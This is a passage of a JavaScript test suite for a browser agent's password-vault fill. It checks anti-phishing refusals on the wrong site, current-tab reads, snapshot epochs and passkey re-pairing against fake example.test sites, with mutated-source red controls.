    curAnswer = { ok: true, targetId: tidO };
    const r2 = await fillC(w1);
    ok(!!(r2 && !r2.ok && r2.code === 'login_phishing' && /other\.example\.test/.test(r2.error || '')) && valOf(tidS) === '' && valOf(tidO) === '',
      'B-21cc: the CURRENT tab on the OTHER site — refused login_phishing naming THAT site truly (the tab the conversation is on), nothing filled anywhere', { r2: r2 && { code: r2.code, error: r2.error } });
    // (3) the current tab cannot be read: refused by name — never the watch's entry, never «most recently seen»
    curAnswer = { ok: false, code: 'current_tab_unreadable', error: 'VibeSpace could not read which tab this conversation is on (its tab list did not answer) — nothing was filled; try again' };
    const r3 = await fillC(w1);
    curAnswer = () => { throw new Error('the gate: the read threw'); };
    const r3t = await fillC(w1);
    w1.shutdown();
    const w4 = await worldOn(Dm, false);
    const r4 = await fillC(w4);
    w4.shutdown();
    ok(!!(r3 && r3.code === 'current_tab_unreadable' && /did not answer/.test(r3.error) && r3t && r3t.code === 'current_tab_unreadable' && r4 && r4.code === 'current_tab_unreadable') && valOf(tidS) === '' && valOf(tidO) === '',
      'B-21cc: a current tab that cannot be read — its read refused, its read threw, no reader at all — the fill is REFUSED BY NAME (current_tab_unreadable), nothing filled: no guess', { r3: r3 && r3.code, r3t: r3t && r3t.code, r4: r4 && r4.code });
    const MC = mutantCopies('b21cc-current-tab', REPO);
    const bdSrcC = fs.readFileSync(path.join(REPO, 'src/server/browser-dialogs.js'), 'utf8');
    // round w41hvnm5h's must, as r2849 builds it: THE SNAPSHOT's REFERENCES go to the CURRENT tab — the note keeps them with NO read,
    // the fill adopts them on the tab IT reads. The route's own note names no tab (the driver's snapshot answer carries none), the
    // watch's entry stands on the OTHER tab; then a fill BY REFERENCE lands
    const w5 = await worldOn(Dm);
    curAnswer = { ok: true, targetId: tidS };
    const ns5 = await w5.noteSnapshot(T, { parsedRefs: [{ ref: '@e7', role: 'textbox', name: 'Password', nth: 0 }] }); // as the route passes it: no tab
    const r5 = await w5.fillVaultField(T, { target: '@e7', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-b21cc'] } });
    ok(!!(ns5 && ns5.ok && r5 && r5.ok) && valOf(tidS) === PW_C && valOf(tidO) === '',
      'B-21cc (round w41hvnm5h → r2849): the route\'s snapshot note (no tab) keeps the references with no read; the fill BY REFERENCE reads the CURRENT tab and adopts them THERE, though the watch\'s entry stands on the other — the value lands there', { ns5, r5: r5 && { ok: r5.ok, code: r5.code, error: r5.error } });
    fkC.setDom(tidS, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
    // the read fails ⇒ nothing is written (the fill then refuses by name); the current tab NOT in scope ⇒ refused before any judgment
    curAnswer = { ok: false, code: 'current_tab_unreadable', error: 'VibeSpace could not read which tab this conversation is on (its tab list did not answer) — nothing was filled; try again' };
    const asked6 = asked;
    const ns6 = await w5.noteSnapshot(T, { parsedRefs: [{ ref: '@e9', role: 'textbox', name: 'Password', nth: 0 }] });
    const askedNote6 = asked - asked6;
    curAnswer = { ok: true, targetId: 'F'.repeat(32) };
    const r6 = await fillC(w5);
    ok(!!(ns6 && ns6.ok && ns6.pending && askedNote6 === 0 && r6 && r6.code === 'target_not_found' && /not one of its own pages here/.test(r6.error || '')) && valOf(tidS) === '' && valOf(tidO) === '',
      'B-21cc (r2849): the note asks nothing even where the read would fail (the snapshot is kept for the fill to judge); a current tab that is not one of this conversation\'s is refused target_not_found before any judgment — nothing filled', { ns6, askedNote6, r6: r6 && { code: r6.code, error: r6.error } });
    // the required small: the fill hands the tab it JUDGED (the refusal's frame sentence is asked of it); no tab judged ⇒ none
    curAnswer = { ok: true, targetId: tidS };
    const j7 = {}; const r7 = await w5.fillVaultField(T, { target: '#nope', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-b21cc'] }, judged: j7 });
    curAnswer = { ok: false, code: 'current_tab_unreadable', error: 'unreadable' };
    const j8 = {}; const r8 = await w5.fillVaultField(T, { target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-b21cc'] }, judged: j8 });
    ok(!!(r7 && !r7.ok && j7.targetId === tidS && r8 && r8.code === 'current_tab_unreadable' && j8.targetId === undefined),
      'B-21cc (round w41hvnm5h): a refusal after the judgment hands the tab it JUDGED (the frame sentence\'s only tab); an unreadable current tab judged none — no frame sentence', { r7: r7 && r7.code, j7, r8: r8 && r8.code, j8 });
    w5.shutdown();
    // RED: the release's snapshot note (the old pick) — the references land on the watch's entry, the OTHER tab; the fill by reference on the current one then fails
    const snapRel = anchored(bdSrcC, '    snapSlots.set(slotKey, { seq, at, tid: null, epoch: ep.seq, navSeqs, specs, unknown: false });\n    return { ok: true, targetId: null, count: specs.size, pending: true, seq };   // r10717 (1): the slot\'s own sequence (the door hands it with a linked tree)\n', '    { const e = pickScopedTabFor(w, target, { targetId }); if (!e || !e.sid) return { ok: false, count: 0 }; writeSnapshotRefs(w, e, specs, { seq, at }); snapSlots.set(slotKey, { seq, at, tid: e.targetId, epoch: null, navSeqs: null, specs: null, unknown: false }); return { ok: true, targetId: e.targetId, count: specs.size }; }\n', 'B-21cc control: the release\'s snapshot pick');
    const DmSnap = MC.load('src/server/browser-dialogs.js', snapRel, 'release-snapshot-pick');
    const wS = await worldOn(DmSnap);
    curAnswer = { ok: true, targetId: tidS };
    const nsS = await wS.noteSnapshot(T, { parsedRefs: [{ ref: '@e7', role: 'textbox', name: 'Password', nth: 0 }] });
    const rS = await wS.fillVaultField(T, { target: '@e7', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-b21cc'] } });
    ok(!!(rS && !rS.ok && rS.code === 'target_not_found') && valOf(tidS) === '',
      'RED CONTROL (B-21cc, round w41hvnm5h): the release\'s snapshot note — the references were written to the watch\'s entry (the OTHER tab), so the fill BY REFERENCE on the current tab is refused target_not_found: the agent\'s retry loop', { nsS, rS: rS && { code: rS.code, error: rS.error } });
    wS.shutdown();
    // the order: a conversation with no tab of its own in scope is refused BEFORE its session is asked (a never-used session's `tab list` binds a tab)
    const fnC = bdSrcC.slice(bdSrcC.indexOf('  async function fillVaultField('), bdSrcC.indexOf('  async function fillVaultField(') + 9000);
    const ctC = bdSrcC.slice(bdSrcC.indexOf('  async function currentTabFor('), bdSrcC.indexOf('  async function currentTabFor(') + 1600);
    const nsC = bdSrcC.slice(bdSrcC.indexOf('  async function noteSnapshot('), bdSrcC.indexOf("  /** B-21cc (r2849): the conversation's NEWEST snapshot"));
    const nsUnnamed = nsC.slice(nsC.indexOf('    const ep = tabEpochOf('));
    ok(ctC.indexOf('if (!hasScopedTab(w, target))') > 0 && ctC.indexOf('if (!hasScopedTab(w, target))') < ctC.indexOf('keeper.currentTabOf(') && gateOf(fnC.includes('const ct = await currentTabFor(w, target, targetId);')) && gateOf(bdSrcC.includes('const sv = snapshotForFill(w, target, e, { ep0, ep1 });')) && nsC.length > 400 && !nsC.includes('currentTabFor(') && !nsC.includes('keeper.') && nsUnnamed.length > 100 && !nsUnnamed.includes('pickScopedTabFor(') && !nsUnnamed.includes('writeSnapshotRefs(') && gateOf((() => { const rs = fs.readFileSync(path.join(REPO, 'src/routes/browser.js'), 'utf8'); return rs.includes('await ctx.dialogs.noteSnapshot(tSnap, { parsedRefs: req.body.snapshotRefs.slice(0, 16384), since });') && rs.includes("const tidF = typeof ctx.dialogs.rememberedTabOf === 'function' ? ctx.dialogs.rememberedTabOf(tF) : null; otherSiteFrame = tidF ? ctx.dialogs.otherSiteFramesFor(tF, { targetId: tidF }) : null;"); })()) && gateOf((() => { const rs = fs.readFileSync(path.join(REPO, 'src/routes/browser.js'), 'utf8'); return /judged\.targetId && typeof D\.otherSiteFramesFor === 'function'\) \{ try \{ framed = D\.otherSiteFramesFor\(t, \{ targetId: judged\.targetId, kind: 'vault' \}\)/.test(rs); })()) && verdictOf((() => { const rs = fs.readFileSync(path.join(REPO, 'src/routes/browser.js'), 'utf8'); const a = rs.indexOf('const r = await D.fillVaultField(t, {'); const b = rs.indexOf('});', a); return a > 0 && b > a && !/targetId/.test(rs.slice(a, b)); })()),
      'B-21cc (r2849): the FILL\'s one read (currentTabFor, asked only once the conversation has a tab of its own in scope) decides the snapshot it uses; the note makes NO read and, naming no tab, writes no tab\'s entry; the route\'s own note passes the verb\'s /resolve instant and no tab, its frame note is asked of the tab the watch knows without a read; the route hands the fill no tab of the caller\'s, and asks the refusal\'s frame sentence of the tab the fill JUDGED only');
    // RED: the release's pick (the watch's own entry, else «most recently seen») — the sign-in tab current, the OTHER judged
    const relSrc = anchored(bdSrcC, fnC.slice(fnC.indexOf('    const ct = await currentTabFor(w, target, targetId);\n'), fnC.indexOf("    if (!e || !e.sid) return { ok: false, code: 'target_not_found', error: targetId ?")), '    const e = pickScopedTabFor(w, target, { targetId });\n', 'B-21cc control: the release\'s pick');
    const DmRel = MC.load('src/server/browser-dialogs.js', relSrc, 'release-pick');
    fkC.setDom(tidS, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
    const wR = await worldOn(DmRel);
    curAnswer = { ok: true, targetId: tidS };
    const rR = await fillC(wR);
    ok(!!(rR && !rR.ok && rR.code === 'login_phishing' && /other\.example\.test/.test(rR.error || '')) && valOf(tidS) === '',
      'RED CONTROL (B-21cc): the release\'s pick — the sign-in tab is the current one, yet the fill judged the watch\'s entry, the OTHER tab: refused login_phishing naming the other site (fb-03ae550a21, exactly)', { rR: rR && { code: rR.code, error: rR.error } });
    // B-8b15 stage 1 (主开发 r9092 (7)): A VAULT FILL BY A REF ENDS AT THE WATCH's ONE DOOR — BY BEHAVIOUR. The kernel keeps Chromium's
    // virtual environment for this leg (any session's end of a tab takes it with its authenticators, box row 2575); the watch carries a
    // passkey store, so it pairs each tab's authenticator. The fill by a reference resolves on its OWN short socket (N2), whose end takes
    // the tab's authenticator; the door pairs it again before the fill returns. RED: a copy of the watch without the fill's door.
    modeC.virtualAuth = true;
    const pkStoreV = () => { let file = null; const PSv = require(path.join(REPO, 'src/browser-passkey-store.js')); return { read: () => file, write: (o) => { file = JSON.parse(JSON.stringify(o)); }, cipher: PSv.cipherOf(crypto, crypto.randomBytes(32)) }; };
    const fillByRef = async (Dmod) => {
      fkC.setDom(tidS, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
      const w = Dmod.create({ keeper: mkKeeper(true), log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: T.browserKey, sessionId: 's-b21cc' }], leaseCountOf: () => 1, logins: lgC, passkeys: pkStoreV() });
      wsC.push(w);
      await w.arm(T.profileId);
      const authS = () => { const x = w._watches.get(T.profileId); const e = x && x.targets.get(tidS); return e && e.pk ? e.pk.auth || null : null; };
      for (let i = 0; i < 200 && !(authS() && fkC.vaKnown(authS())); i++) await new Promise((r) => setTimeout(r, 10));
      const a0 = authS();
      curAnswer = { ok: true, targetId: tidS };
      await w.noteSnapshot(T, { parsedRefs: [{ ref: '@e8', role: 'textbox', name: 'Password', nth: 0 }] });
      const r = await w.fillVaultField(T, { target: '@e8', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-b21cc'] } });
      const a1 = authS();
      const out = { ok: !!(r && r.ok), code: r && r.code, filled: valOf(tidS) === PW_C, a0: !!a0 && fkC.vaKnown(a0) === false, paired: !!a1 && a1 !== a0, known: fkC.vaKnown(a1) };
      w.shutdown();
      return out;
    };
    const vf = await fillByRef(Dm);
    ok(vf.ok && vf.filled && vf.a0 && vf.paired && vf.known,
      'B-8b15 stage 1 (r9092 (7)): a vault fill BY A REFERENCE — its resolution\'s short socket took the tab\'s virtual authenticator at its end; the watch\'s ONE door paired it again before the fill returned: the value filled, the authenticator KNOWN', vf);
    const noDoorV = anchored(bdSrcC, "        await tabLetGo(w.profileId, e.targetId, 'a ref\\'s resolution', { hard: !!(await rEnd.wait()).hard });", '        // (no door)', 'B-8b15: the fill without its door');
    const vfRed = await fillByRef(MC.load('src/server/browser-dialogs.js', noDoorV, 'b8b15-fill-no-door'));
    ok(vfRed.ok && vfRed.filled && !vfRed.known, 'B-8b15 RED «the fill without its door»: the same fill — the tab\'s authenticator stays GONE when it returns', vfRed);
    modeC.virtualAuth = false;
    for (const r of copiesCensus(MC.files, MC.dir, REPO, { label: 'B-21cc controls: ' })) ok(verdictOf(r.pass), r.name, r.detail);
  } finally {
    for (const w of wsC) { try { w.shutdown(); } catch { } }
    LF?.clearAllFilledSecrets?.();
    engC.close();
    await fkC.close();
    endAndRemove(ROOT4C);
  }
}

// ═══ ④d B-21cc line 520's follow (主开发 r2760 → the lane's proposal → r2849): A SNAPSHOT MAKES NO READ — the fill decides by the tab epoch ═══
// A snapshot is the most asked verb of an agent browser and it gets no slower for a fill that may never come: the note keeps the
// conversation's NEWEST snapshot in ONE slot (references and counts only) with NO spawn and NO browser call; the fill, which reads the
// current tab anyway, adopts it only when no mover of the ONE list came between (the epoch the same before and after its read and the
// slot's own) and the tab has not navigated — else it refuses BY NAME and asks for a fresh snapshot. The SITE is judged on the tab the
// fill reads, whatever the slot says. Each condition of r2849 with its leg and its red; two made-up sites (shop / other .example.test).
console.log('④d B-21cc (r2849): the snapshot\'s note makes no read; the fill adopts the newest snapshot only when no mover came between');
if (typeof LF?.resolveSnapshotRef === 'function') {
  const ROOT4D = scratch('vl-b21cc-epoch');
  fs.rmSync(ROOT4D, { recursive: true, force: true });
  fs.mkdirSync(ROOT4D, { recursive: true });
  const fkD = await startFakeKernel({ firstUrl: 'https://shop.example.test/login', mode: { standard: true } });
  const engD = VE.create({ dataDir: ROOT4D, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
  await engD.setup('B21ccEpoch#Master9');
  const wsD = [];
  const sleepD = (ms) => new Promise((r) => setTimeout(r, ms));
  const waitD = async (pred, ms = 3000) => { const t0 = Date.now(); while (Date.now() - t0 < ms) { if (await pred()) return true; await sleepD(15); } return false; };
  try {
    const gD = GS.create({ memory: true });
    const lgD = Lm.create({ vault: engD, grants: () => gD, log: () => {}, forYou: { add: () => 'fy-1', resolve() {} } });
    const PW_D = 'B21ccEpoch!' + crypto.randomBytes(4).toString('hex');
    lgD.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: PW_D }, { who: 'owner' });
    lgD.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-b21cc-d');
    let cur = null;
    let leasesNow = [];   // r3159: the leases the conversation still holds (the prune asks the keeper)
    const kcalls = [], inputFns = [], leaseFns = [];
    // the keeper stand-in: EVERY member it is asked for is counted — any call during a note is a read
    const mkKeeperD = ({ road = 'mediated', clock = null } = {}) => new Proxy({
      ...(clock ? { clock } : {}),
      cdpEndpointFor: async () => ({ ok: true, url: fkD.wsUrl }),
      onLease: (fn) => { leaseFns.push(fn); return () => {}; },
      onInput: (fn) => { inputFns.push(fn); return () => {}; },
      saveLoginFenceState() {},
      loginFenceStateOf: () => null,
      loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ proxy: road === 'mediated', ephemeral, remoteSession, hasCdp: Boolean(fkD.wsUrl), action }),
      currentTabOf: async () => (typeof cur === 'function' ? cur() : cur),
      leasesFor: () => leasesNow.slice(),
    }, { get(o, p) { const v = o[p]; return typeof v === 'function' ? (...a) => { kcalls.push(String(p)); return v.apply(o, a); } : v; } });
    const T = { profileId: 'bp-b21cc-d', browserKey: 'bk-b21ccd' };
    const SHOP = 'https://shop.example.test/login', OTHER = 'https://other.example.test/account';
    const tidS = fkD.targets()[0].targetId;
    const tidO = fkD.addTarget(OTHER);
    const resetD = () => { fkD.setDom(tidS, { url: SHOP, elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] }); fkD.setDom(tidO, { url: OTHER, elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] }); };
    resetD();
    const REF = (ref = '@e5', name = 'Password') => [{ ref, role: 'textbox', name, nth: 0 }];
    const worldD = async (Dmod, o = {}) => {
      const w = Dmod.create({ keeper: mkKeeperD(o), log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: T.browserKey, sessionId: 's-b21cc-d' }], leaseCountOf: () => 1, logins: lgD });
      wsD.push(w);
      await w.arm(T.profileId);
      // both tabs watched (their sessions attached) before a scene: a NAMED note on each; the scenes' own notes replace the slot
      for (const tid of [tidO, tidS]) for (let i = 0; i < 60; i++) { const a = await w.noteSnapshot(T, { parsedRefs: REF('@e0'), targetId: tid }); if (a && a.ok) break; await sleepD(10); }
      return w;
    };
    const valOf = (tid) => (fkD.readDomValues(tid) || {}).pw || '';
    const fillRef = (w, ref = '@e5') => w.fillVaultField(T, { target: ref, spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-b21cc-d'] } });
    const noteNow = async (w, ref = '@e5', name = 'Password') => { await sleepD(3); return w.noteSnapshot(T, { parsedRefs: REF(ref, name), since: Date.now() }); }; // as the route passes it: no tab, the verb's /resolve instant
    const refusedMoved = (r) => !!(r && !r.ok && r.code === 'target_not_found' && /the tab changed since the last snapshot/.test(r.error || '') && /snapshot -i/.test(r.error || ''));
    const MD = mutantCopies('b21cc-epoch', REPO);
    const bdD = fs.readFileSync(path.join(REPO, 'src/server/browser-dialogs.js'), 'utf8');

    // (1) NO READ ON ANY SNAPSHOT — on the mediated road and on the plain one: zero keeper calls, zero browser calls
    const zero = {};
    for (const road of ['mediated', 'plain']) {
      const w = await worldD(Dm, { road });
      await waitD(async () => { const m = fkD.mark(); await sleepD(60); return fkD.mark() === m; }); // the watch quiet first
      await sleepD(3);
      kcalls.length = 0;
      const m0 = fkD.mark();
      const n = await w.noteSnapshot(T, { parsedRefs: REF('@e5'), since: Date.now() });
      zero[road] = { n, keeperCalls: kcalls.slice(), browserCalls: fkD.mark() - m0 };
      if (road === 'mediated') {
        cur = { ok: true, targetId: tidS }; kcalls.length = 0;
        const r = await fillRef(w);
        zero.fill = { ok: !!(r && r.ok), code: r && r.code, error: r && r.error, reads: kcalls.filter((x) => x === 'currentTabOf').length, landed: valOf(tidS) === PW_D && valOf(tidO) === '' };
        resetD();
      }
      w.shutdown();
    }
    ok(!!(zero.mediated.n && zero.mediated.n.ok && zero.mediated.n.pending && zero.mediated.keeperCalls.length === 0 && zero.mediated.browserCalls === 0 && zero.plain.n && zero.plain.n.ok && zero.plain.keeperCalls.length === 0 && zero.plain.browserCalls === 0),
      'B-21cc (r2849 (1)): NO READ ON ANY SNAPSHOT — the note asks the keeper NOTHING (no driver spawn) and the browser NOTHING, on the mediated road and on the plain one; it keeps the snapshot for the fill', zero);
    ok(!!(zero.fill && zero.fill.ok && zero.fill.reads === 1 && zero.fill.landed), 'B-21cc (r2849): the FILL reads the current tab once (its own read, as before) and adopts the kept snapshot there — the value lands in the current tab, none in the other', zero.fill);
    {
      const readSrc = anchored(bdD, '    const slotKey = slotKeyOf(pid, target && target.browserKey);\n', '    const slotKey = slotKeyOf(pid, target && target.browserKey);\n    { const ct = await currentTabFor(w, target, targetId); if (!ct.ok) return { ok: false, count: 0, code: ct.code }; } // 473fa577c: the read on every snapshot\n', 'B-21cc control: the read on the snapshot');
      const w = await worldD(MD.load('src/server/browser-dialogs.js', readSrc, 'note-reads'));
      cur = { ok: true, targetId: tidS }; kcalls.length = 0;
      const n = await noteNow(w);
      const reads = kcalls.filter((x) => x === 'currentTabOf').length;
      w.shutdown();
      ok(reads === 1, 'RED CONTROL (B-21cc r2849 (1)): 473fa577c\'s note — every snapshot asks the keeper for the current tab (one spawn of the driver\'s `tab list`): the zero-read leg above can go red', { reads, n });
    }

    // (2) THE MOVERS, ONE LIST: after each class a fill by reference refuses by name; with none (or the person's OWN window) it lands
    const w2 = await worldD(Dm);
    cur = { ok: true, targetId: tidS };
    const scene = async (label, move) => {
      resetD();
      const n = await noteNow(w2);
      const moved = await move();
      const r = await fillRef(w2);
      const res = { label, noted: !!(n && n.ok), moved, code: r && r.code, error: r && r.error, refused: refusedMoved(r), landed: valOf(tidS) === PW_D, nothing: valOf(tidS) === '' && valOf(tidO) === '' };
      resetD();
      return res;
    };
    const fire = (fns, ev) => { for (const fn of fns) fn(ev); return fns.length > 0; };
    const ctl = await scene('no mover (control)', async () => true);
    const ctlHuman = await scene('the person\'s OWN browsing window letting go (nobody\'s conversation: no mover)', async () => fire(inputFns, { kind: 'handback', human: true, browserKey: T.browserKey, profileId: T.profileId, state: {} }));
    let popup = null;
    const movers = [
      ['the conversation\'s own tab verb on the CLI road (the route\'s /resolve start and /audit end; a failed or closing one too — test-browser-tabs walks the route)', async () => w2.moveTab('tab-verb', { browserKey: T.browserKey }).ok],
      ['the conversation\'s own tab verb on the server\'s tab road (its start and its end — test-browser-tabs)', async () => w2.moveTab('tab-route', { browserKey: T.browserKey }).ok],
      ['a HELPER of the conversation (its child handle) moving a tab — the parent\'s epoch', async () => w2.moveTab('tab-verb', { browserKey: T.browserKey + '.1' }).ok],
      ['a page BORN in the browser (a popup the driver may follow)', async () => { popup = fkD.addTarget('https://shop.example.test/popup'); return waitD(() => fkD.calls().some((c) => c.method === 'Target.attachToTarget' && c.params && c.params.targetId === popup)); }],
      ['a page GONE (the driver\'s tab closed moves it to another)', async () => { const okc = fkD.closeTarget(popup); await sleepD(80); return okc; }],
      ['the person\'s tab act (the live view, browser-stream: its start and its end)', async () => w2.moveTab('person-tab-act', { profileId: T.profileId }).ok],
      ['a TAKEOVER (the keeper\'s input event)', async () => fire(inputFns, { kind: 'takeover', browserKey: T.browserKey, profileId: T.profileId, state: {} })],
      ['a HANDBACK (the keeper\'s input event)', async () => fire(inputFns, { kind: 'handback', browserKey: T.browserKey, profileId: T.profileId, state: {} })],
      ['the watch BLIND (its socket dropped, then watched again)', async () => { const m0 = fkD.mark(); fkD.dropSockets(); await sleepD(60); await w2.arm(T.profileId); const back = await waitD(() => fkD.calls().filter((c) => c.seq > m0 && c.method === 'Page.enable').length >= 2); await sleepD(80); return back; }],
    ];
    const mv = [];
    for (const [label, move] of movers) mv.push(await scene(label, move));
    w2.shutdown();
    ok(gateOf(ctl.noted) && gateOf(ctl.landed) && gateOf(ctlHuman.noted) && verdictOf(ctlHuman.landed), 'B-21cc (r2849 (2)): with NO mover the kept snapshot is adopted and the value lands — the person\'s OWN browsing window (nobody\'s conversation) moves nothing', { ctl, ctlHuman });
    ok(mv.length === 9 && verdictOf(mv.every((x) => x.noted && x.moved === true && x.refused && x.nothing)),
      'B-21cc (r2849 (2)): THE MOVERS — after each class (the conversation\'s own tab verbs on both roads, a helper\'s, a page born, a page gone, the person\'s tab act, a takeover, a handback, the watch blind) a fill BY REFERENCE refuses by name and asks for a fresh snapshot; nothing filled anywhere',
      mv.map((x) => ({ label: x.label, noted: x.noted, moved: x.moved, code: x.code, error: x.error, nothing: x.nothing })));
    {
      const noEpoch = anchored(bdD, '    if (s.epoch !== ep0 || ep0 !== ep1 || !s.navSeqs || !s.navSeqs.has(e.targetId)) return { ok: false, why: moved };\n', '    if (!s.navSeqs || !s.navSeqs.has(e.targetId)) return { ok: false, why: moved };\n', 'B-21cc control: the epoch not asked');
      const w = await worldD(MD.load('src/server/browser-dialogs.js', noEpoch, 'no-epoch'));
      cur = { ok: true, targetId: tidS }; resetD();
      await noteNow(w);
      fire(inputFns, { kind: 'handback', browserKey: T.browserKey, profileId: T.profileId, state: {} });
      const r = await fillRef(w);
      const landed = valOf(tidS) === PW_D;
      resetD(); w.shutdown();
      ok(!!(r && r.ok && landed), 'RED CONTROL (B-21cc r2849 (2)): the epoch not asked — after a handback the OLD snapshot is adopted on the read tab (an @ref the agent saw before the move): the movers leg can go red', { r: r && { ok: r.ok, code: r.code } });
    }
    // THE ONE PLACE: every write of the epoch is inside moveTab; every caller of moveTab across src/ is a row of this closed list
    const srcFiles = {};
    for (const rel of fs.readdirSync(path.join(REPO, 'src'), { recursive: true })) { if (String(rel).endsWith('.js')) srcFiles['src/' + rel] = fs.readFileSync(path.join(REPO, 'src', String(rel)), 'utf8'); }
    const moverCensus = (files) => {
      const d = files['src/server/browser-dialogs.js'] || '';
      const a = d.indexOf('  function moveTab('), b = d.indexOf("  /** The epoch a conversation's tab stands at");
      const out = { body: a > 0 && b > a, writesOutside: [], calls: [] };
      for (const [rel, s] of Object.entries(files)) {
        for (const pat of ['tabMoves.byConv.set(', 'tabMoves.byProfile.set(', 'tabMoves.byDriver.set(', '++tabMoveSeq', 'tabMoveSeq++', 'tabMoveSeq +=']) { let i = -1; while ((i = s.indexOf(pat, i + 1)) >= 0) if (!(rel === 'src/server/browser-dialogs.js' && i > a && i < b)) out.writesOutside.push(`${rel}: ${pat}`); }
        const re = /moveTab\((?:'([a-z-]+)'|(ev\.kind))/g; let m;
        while ((m = re.exec(s))) out.calls.push(`${rel}: ${m[1] || m[2]}`);
      }
      out.calls.sort();
      return out;
    };
    const MOVER_ROWS = ['src/routes/browser.js: tab-route', 'src/routes/browser.js: tab-route', 'src/routes/browser.js: tab-verb', 'src/routes/browser.js: tab-verb', 'src/server/browser-dialogs.js: ev.kind', 'src/server/browser-dialogs.js: page-born', 'src/server/browser-dialogs.js: page-gone', 'src/server/browser-dialogs.js: watch-down', 'src/server/browser-stream.js: person-tab-act'];
    const mc = moverCensus(srcFiles);
    const dSrc = srcFiles['src/server/browser-dialogs.js'];
    ok(gateOf(mc.body) && mc.writesOutside.length === 0 && JSON.stringify(mc.calls) === JSON.stringify(MOVER_ROWS) && gateOf(dSrc.includes("const TAB_MOVERS = Object.freeze(['tab-verb', 'tab-route', 'page-born', 'page-gone', 'watch-down', 'person-tab-act', 'takeover', 'handback']);")) && verdictOf(dSrc.includes("(ev.kind !== 'takeover' && ev.kind !== 'handback')) return; moveTab(ev.kind,")),
      'B-21cc (r2849 (2)): THE MOVERS ARE A LIST IN ONE PLACE — the epoch is written only inside moveTab, and its callers across src/ are exactly the list (the routes\' tab verbs at start and end on both roads, the watch\'s page born / gone / blind, the keeper\'s takeover and handback, the live view\'s person\'s tab act)', { writesOutside: mc.writesOutside, calls: mc.calls });
    {
      const planted = { ...srcFiles, 'src/server/browser-dialogs.js': anchored(dSrc, '    w.targets.set(tid, e);\n', '    w.targets.set(tid, e); tabMoves.byProfile.set(w.profileId, { seq: ++tabMoveSeq, at: now() });\n', 'B-21cc census control: a bump outside moveTab') };
      const extra = { ...srcFiles, 'src/server/browser-tabs-x.js': "dialogs.moveTab('page-born', { profileId: 'x' });" };
      const p1 = moverCensus(planted), p2 = moverCensus(extra);
      ok(p1.writesOutside.length === 2 && JSON.stringify(p2.calls) !== JSON.stringify(MOVER_ROWS), 'RED CONTROL (r2849 (2)): a bump written outside moveTab, and a caller not on the list, each fail the census above', { p1: p1.writesOutside, p2: p2.calls.length });
    }

    // (3) THE SITE IS JUDGED ON THE TAB THE FILL READS, whatever the slot says
    const w3 = await worldD(Dm);
    resetD(); await noteNow(w3);
    cur = { ok: true, targetId: tidO }; // a mover the hub could not see: the tab read is the other site
    const r3a = await fillRef(w3);
    const a3 = { code: r3a && r3a.code, error: r3a && r3a.error, s: valOf(tidS), o: valOf(tidO) };
    resetD(); await noteNow(w3);
    cur = { ok: true, targetId: tidS }; w3.noteActiveTab(T, tidO); // the watch's own entry names the other
    const r3b = await fillRef(w3);
    const b3 = { ok: !!(r3b && r3b.ok), code: r3b && r3b.code, s: valOf(tidS) === PW_D, o: valOf(tidO) };
    resetD(); w3.shutdown();
    ok(a3.code === 'login_phishing' && gateOf(/other\.example\.test/.test(a3.error || '')) && a3.s === '' && a3.o === '', 'B-21cc (r2849 (3)): THE SITE IS JUDGED ON THE TAB THE FILL READS — the snapshot kept with no tab, the tab read on another site: THAT site\'s grant decides (refused, naming it); nothing of the value reaches either page', a3);
    ok(gateOf(b3.ok) && gateOf(b3.s) && b3.o === '', 'B-21cc (r2849 (3)): …and the tab read on the granted site: the value lands THERE only, though the watch\'s own entry names the other', b3);
    {
      const pickSrc = anchored(bdD, "    const e = pickScopedTabFor(w, target, { targetId: ct.targetId });\n    if (!e || !e.sid) return { ok: false, code: 'target_not_found', error: targetId ?", "    const e = pickScopedTabFor(w, target, { targetId });\n    if (!e || !e.sid) return { ok: false, code: 'target_not_found', error: targetId ?", 'B-21cc control: the fill on the watch\'s entry, not the tab it read');
      const w = await worldD(MD.load('src/server/browser-dialogs.js', pickSrc, 'fill-on-entry'));
      resetD(); await noteNow(w);
      cur = { ok: true, targetId: tidO }; w.noteActiveTab(T, tidS);
      const r = await fillRef(w);
      const reachedS = valOf(tidS) === PW_D;
      resetD(); w.shutdown();
      ok(verdictOf(reachedS), 'RED CONTROL (r2849 (3)): a fill on the watch\'s entry (the release\'s pick) puts the value in a page the conversation is NOT on — the leg above can go red', { r: r && { ok: r.ok, code: r.code } });
    }

    // (4) THE SLOT: references and counts only; one per conversation, replaced by a newer note, gone with the conversation
    const w4 = await worldD(Dm);
    resetD();
    const n4 = await noteNow(w4, '@e7');
    const sl1 = w4.snapshotSlotOf(T);
    const T2 = { profileId: T.profileId, browserKey: 'bk-b21ccd2' };
    await w4.noteSnapshot(T2, { parsedRefs: REF('@e8'), since: Date.now() });
    await noteNow(w4, '@e9');
    const sl2 = w4.snapshotSlotOf(T), sl2b = w4.snapshotSlotOf(T2);
    cur = { ok: true, targetId: tidS };
    const r4 = await fillRef(w4, '@e9');
    const sl3 = w4.snapshotSlotOf(T);
    resetD();
    fire(leaseFns, { kind: 'detach', browserKey: T.browserKey + '.1', profileId: T.profileId }); // a helper's lease ends
    const afterHelper = w4.snapshotSlotOf(T);
    fire(leaseFns, { kind: 'detach', browserKey: T.browserKey, profileId: T.profileId }); // the conversation's own lease ends
    const afterEnd = w4.snapshotSlotOf(T), otherStays = w4.snapshotSlotOf(T2);
